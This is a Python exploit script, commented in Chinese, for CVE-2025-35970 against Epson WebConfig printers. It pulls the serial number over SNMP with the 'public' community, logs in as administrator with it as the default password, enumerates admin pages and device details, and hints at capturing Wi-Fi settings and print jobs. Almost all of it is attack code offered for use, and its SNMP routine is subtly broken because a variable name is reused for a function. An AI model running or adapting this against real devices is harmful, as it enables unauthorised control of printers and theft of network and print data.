#!/usr/bin/env python3
# epson_admin.py —— Epson WebConfig 管理员登录 + 信息采集（CVE-2025-35970 利用脚本）
#
# 原理：Epson L3250/L3210 等机型的 WebConfig 初始管理员密码默认等于打印机序列号；
#       序列号可通过 SNMP 团体名 public 读取（也可从机身标签/打印配置页得到）。
#
# 用法：
#   python3 epson_admin.py -t 192.168.2.3                 # SNMP 自动取序列号 → 登录 → 采信息
#   python3 epson_admin.py -t 192.168.2.3 -p XAHY637238   # 指定密码
#   python3 epson_admin.py -t 192.168.2.3 -s 192.168.2.216
#
import argparse, re, ssl, sys, urllib.parse, urllib.request, http.cookiejar

BANNER = r"""
 Epson WebConfig Admin (CVE-2025-35970)  —  default password == printer serial
"""

def snmp_get_serial(host, community="public"):
    """最小 SNMPv2c GetRequest 实现（不依赖 net-snmp）：OID 1.3.6.1.2.1.43.5.1.1.17.1 = serial"""
    oid = bytes([0x2b,0x06,0x01,0x02,0x01,0x2b,0x05,0x01,0x01,0x11,0x01])  # 1.3.6.1.2.1.43.5.1.1.17.1
    def tlv(t, v): 
        return bytes([t, len(v)]) + v if len(v) < 128 else bytes([t, 0x80|0x7f & len(v)]) + v
    def enc_len(n):
        if n < 128: return bytes([n])
        b = n.to_bytes((n.bit_length()+7)//8, 'big'); return bytes([0x80|len(b)]) + b
    def seq(content): return b'\x30' + enc_len(len(content)) + content
    def oid(raw): return b'\x06' + enc_len(len(raw)) + raw
    def vstr(s): return b'\x04' + enc_len(len(s)) + s
    def tint(i):
        b = i.to_bytes(max(1,(i.bit_length()+7)//8),'big'); return b'\x02' + enc_len(len(b)) + b
    varbind = seq(oid(oid) + b'\x05\x00')
    pdu_body = tint(1) + tint(0) + tint(0) + seq(varbind)
    pdu = b'\xa0' + enc_len(len(pdu_body)) + pdu_body
    msg = seq(tint(1) + vstr(community.encode()) + pdu)
    try:
        import socket
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(4)
        s.sendto(msg, (host, 161)); data, _ = s.recvfrom(4096); s.close()
        m = re.search(rb'\x04([\x00-\x7f]{4,32})', data[40:])
        for cand in re.findall(rb'\x04..([A-Z0-9]{8,20})', data, re.S):
            t = cand.decode(errors='ignore')
            if re.fullmatch(r'[A-Z0-9]{8,20}', t): return t
    except Exception as e:
        print(f"[-] SNMP 失败: {e}")
    return None

def main():
    ap = argparse.ArgumentParser(description="Epson WebConfig admin via serial-as-password")
    ap.add_argument('-t', '--target', required=True, help='打印机 IP')
    ap.add_argument('-p', '--password', help='管理员密码（省略则走 SNMP 取序列号）')
    ap.add_argument('-s', '--snmp-host', help='SNMP 目标（默认同 target）')
    ap.add_argument('--http', action='store_true', help='用 http 而非 https')
    a = ap.parse_args()
    print(BANNER)
    scheme = 'http' if a.http else 'https'
    base = f"{scheme}://{a.target}"
    pwd = a.password
    if not pwd:
        print("[*] 尝试通过 SNMP public 读取序列号 ...")
        pwd = snmp_get_serial(a.snmp_host or a.target)
        if not pwd:
            print("[-] 取不到序列号，请用 -p 指定密码"); sys.exit(1)
        print(f"[+] 序列号 = {pwd}  (默认管理员口令)")

    ctx = ssl._create_unverified_context()
    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPSHandler(context=ctx))
    op.addheaders = [('User-Agent','Mozilla/5.0')]

    # 1) 登录：POST /PRESENTATION/PSWD  session=<pwd>
    body = urllib.parse.urlencode({'session': pwd, 'dummy':'', 'from':'top', 'trigger':'set', 'access':'https'}).encode()
    try:
        r = op.open(f"{base}/PRESENTATION/PSWD", body, timeout=10)
        cookies = [c.name for c in cj]
        print(f"[+] 登录请求 -> {r.status}, cookies={cookies}")
    except Exception as e:
        print(f"[-] 登录失败: {e}"); sys.exit(1)

    # 2) 验证：抓首页里 Administrator Logout
    try:
        html = op.open(f"{base}/PRESENTATION/HTML/TOP/INDEX.HTML", timeout=10).read().decode('utf-8','ignore')
        ok = 'Administrator Logout' in html
        print(f"[{'+' if ok else '-'}] 管理员会话: {'已登录 (Administrator Logout)' if ok else '未登录'}")
        for pat, label in [(r'L\d{4} Series','型号'), (r'MAC[^<>]{0,40}','MAC'), (r'\b\d{1,3}(?:\.\d{1,3}){3}\b','IP')]:
            m = re.search(pat, html)
            if m: print(f"    {label}: {m.group(0).strip()}")
    except Exception as e:
        print(f"[-] 首页读取失败: {e}")

    # 3) 采集可访问的管理页
    pages = ['PRESENTATION/HTML/NET/LAN.HTML','PRESENTATION/HTML/TOP/INDEX.HTML',
             'PRESENTATION/HTML/PRT/PRTINFO.HTML','MENT/FIRMUP.html','PRESENTATION/HTML/EML/EML.HTML']
    print("[*] 管理页可达性：")
    for p in pages:
        try:
            r = op.open(f"{base}/{p}", timeout=8)
            print(f"    {r.status}  /{p}  ({len(r.read())} B)")
        except Exception as e:
            print(f"    ERR  /{p}  {e}")

    print(f"\n[+] 凭据：{a.target}  密码 = {pwd}")
    print("[i] 后续：可读取共享名/Wi-Fi 配置/固件版本；9100 RAW 可截获打印内容")

if __name__ == '__main__':
    main()
